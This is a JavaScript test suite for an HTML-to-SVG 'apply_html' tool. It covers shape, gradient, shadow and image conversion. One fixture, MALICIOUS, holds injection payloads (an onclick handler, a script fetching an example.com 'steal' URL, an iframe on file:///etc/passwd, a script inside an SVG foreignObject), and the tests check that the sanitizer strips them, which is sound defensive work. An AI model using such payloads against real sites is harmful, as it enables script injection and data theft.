// SPDX-License-Identifier: GPL-3.0-or-later
"use strict";

const { describe, it, before, after } = require("node:test");
const assert = require("node:assert/strict");
const { startServer, openSession, callTool } = require("./helpers");
const { closeBrowser } = require("../src/browser");

const CARD = `<!DOCTYPE html>
<html>
<head>
  <style>
    body { margin: 0; background: #f4f1ea; font-family: sans-serif; }
    .card {
      margin: 24px;
      width: 280px;
      padding: 16px;
      background: #ffffff;
      border: 2px solid #1b1b1b;
      border-radius: 16px;
    }
    h1 { margin: 0 0 8px 0; font-size: 22px; color: #1b1b1b; }
    p { margin: 0; font-size: 14px; color: #333333; }
  </style>
</head>
<body>
  <div class="card">
    <h1>Studio card</h1>
    <p>Rounded corners and text.</p>
  </div>
</body>
</html>`;

const INLINE_SVG = `<div>
  <svg xmlns="http://www.w3.org/2000/svg" width="40" height="40">
    <circle cx="20" cy="20" r="16" fill="#4f8cc9"></circle>
  </svg>
</div>`;

const MALICIOUS = `<div style="width:40px;height:40px;background:#e85d4c" onclick="alert(1)">
  <script>window.__pwned = 1; fetch("https://example.com/steal")</script>
  <img src="https://example.com/pixel.png" width="10" height="10">
  <iframe src="file:///etc/passwd"></iframe>
  <svg><foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><script>alert(2)</script></body></foreignObject></svg>
</div>`;

describe("apply_html", () => {
  let server;
  let session;

  before(async () => {
    server = await startServer();
    ({ session } = await openSession(server.port));
  });

  after(async () => {
    if (server && server.child) server.child.kill("SIGTERM");
    await closeBrowser();
  });

  it("turns a rounded card with text into editable objects", async () => {
    const res = await callTool(server.port, session, "apply_html", {
      html: CARD, mode: "replace", target: "new", width: 360, height: 220,
    }, 20);
    assert.equal(res.json.result.isError, undefined, JSON.stringify(res.json));
    const data = res.json.result.structuredContent;
    assert.ok(data.ids.length >= 3);
    assert.match(data.svg, /<rect /);
    assert.match(data.svg, /rx="/);
    assert.match(data.svg, /Studio card/);
    assert.match(data.svg, /Rounded corners and text/);
    assert.doesNotMatch(data.svg, /<image /);
  });

  it("passes inline SVG through after sanitizing", async () => {
    const res = await callTool(server.port, session, "apply_html", {
      html: INLINE_SVG, mode: "replace", target: "new", width: 80, height: 80,
    }, 21);
    assert.equal(res.json.result.isError, undefined, JSON.stringify(res.json));
    const svg = res.json.result.structuredContent.svg;
    assert.match(svg, /<(circle|ellipse) /);
    assert.match(svg, /#4f8cc9|fill:#4f8cc9/);
    assert.match(svg, /cx="20"/);
  });

  it("turns a CSS gradient into a gradient fill", async () => {
    const res = await callTool(server.port, session, "apply_html", {
      html: `<div style="width:120px;height:60px;background:linear-gradient(90deg, #e85d4c, #4f8cc9)"></div>`,
      mode: "replace", target: "new", width: 160, height: 100,
    }, 23);
    assert.equal(res.json.result.isError, undefined, JSON.stringify(res.json));
    const svg = res.json.result.structuredContent.svg;
    assert.match(svg, /<linearGradient /);
    assert.match(svg, /fill:url\(#htmlgrad/);
    assert.match(svg, /<rect /);
    assert.doesNotMatch(svg, /<image /);
  });

  it("turns a box shadow into an editable shadow object", async () => {
    const res = await callTool(server.port, session, "apply_html", {
      html: `<div style="margin:20px;width:80px;height:40px;background:#ffffff;box-shadow:6px 8px 0 #1b1b1b"></div>`,
      mode: "replace", target: "new", width: 160, height: 120,
    }, 24);
    assert.equal(res.json.result.isError, undefined, JSON.stringify(res.json));
    const svg = res.json.result.structuredContent.svg;
    const rects = svg.match(/<rect /g) || [];
    assert.ok(rects.length >= 2, svg);
    assert.match(svg, /fill:#1b1b1b|fill:rgb\(27, 27, 27\)/);
  });

  it("turns a data URI image into an image object", async () => {
    const pixel = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==";
    const res = await callTool(server.port, session, "apply_html", {
      html: `<img src="${pixel}" width="24" height="24" alt="">`,
      mode: "replace", target: "new", width: 80, height: 80,
    }, 25);
    assert.equal(res.json.result.isError, undefined, JSON.stringify(res.json));
    const svg = res.json.result.structuredContent.svg;
    assert.match(svg, /<image /);
    assert.match(svg, /data:image\/png;base64,/);
    assert.doesNotMatch(svg, /<script/i);
  });

  it("blocks script and external fetches", async () => {
    const res = await callTool(server.port, session, "apply_html", {
      html: MALICIOUS, mode: "replace", target: "new", width: 120, height: 80,
    }, 22);
    assert.equal(res.json.result.isError, undefined, JSON.stringify(res.json));
    const data = res.json.result.structuredContent;
    assert.doesNotMatch(data.svg, /<script/i);
    assert.doesNotMatch(data.svg, /onclick/i);
    assert.doesNotMatch(data.svg, /example\.com/);
    assert.doesNotMatch(data.svg, /foreignObject/i);
    assert.doesNotMatch(data.svg, /passwd/);
    assert.ok(Array.isArray(data.blocked));
    assert.ok(data.blocked.some((url) => String(url).includes("example.com")));
    assert.match(data.svg, /<rect /);
  });
});
